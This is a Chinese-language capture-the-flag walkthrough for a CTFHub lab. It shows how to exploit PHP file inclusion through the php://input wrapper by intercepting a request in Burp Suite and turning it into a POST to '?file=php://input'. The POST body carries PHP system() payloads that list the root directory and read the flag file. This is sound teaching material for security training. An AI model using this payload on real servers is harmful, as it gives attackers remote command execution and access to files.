# php://input

- **原理**：`php://input` 可以读取原始 POST 请求体，配合文件包含会把 POST 内容当作 PHP 文件执行；常用于无上传点、无命令执行入口的代码执行场景。
- **条件**：`allow_url_include=On`。
- **适用场景**：页面只给出一段 PHP 源码、没有 shell 入口，需要借助文件包含 + `php://input` 提交代码执行命令。

## 解题步骤

### 1. 打开靶场页面

浏览器地址栏访问靶场链接，回车后看到一页 PHP 源代码，页面底部提示 `i don't have shell, how to get flag?`。

### 2. 用 Burp 抓包

1. 打开 Burp Suite，切到 **Proxy** 标签 → **Intercept** 子标签；
2. 确认 `Intercept is on`（若为灰色 off，点一下开启）；
3. 回到浏览器刷新靶场页面（F5）；
4. 切回 Burp，即可抓到本次访问的 GET 请求：

```http
GET / HTTP/1.1
Host: challenge-xxxx.sandbox.ctfhub.com:10800
...
```

### 3. 发送到 Repeater

在抓到的请求上右键，选择 **Send to Repeater**，然后切到顶部 **Repeater** 标签，即可看到该请求。

### 4. 改请求（关键一步）

改动两处：

**① 请求行**：把

```http
GET / HTTP/1.1
```

改成

```http
POST /?file=php://input HTTP/1.1
```

即把 `GET` 改为 `POST`，路径后追加 `?file=php://input`。

**② 请求体**：在请求头下方空一行，写入一行 PHP 代码，先列目录：

```php
<?php system("ls /");?>
```

改完整体请求大致如下（原有请求头保留不删，代码行与头部之间必须空一行，符合 HTTP 格式要求）：

```http
POST /?file=php://input HTTP/1.1
Host: challenge-xxxx.sandbox.ctfhub.com:10800
User-Agent: Mozilla/5.0 ...
Accept: ...

<?php system("ls /");?>
```

### 5. 发送并查看结果

点 Repeater 左上角 **Send**，在右侧 Response 窗口查看根目录列表，找到 flag 文件（如 `flag_xxxxxxxx`）。

### 6. 读取 flag

把请求体中的代码改为读取该文件：

```php
<?php system("cat /flag_xxxxxxxx");?>
```

再次点 **Send**，Response 中即返回 flag，复制到题目输入框提交。

- **Flag**：`________`
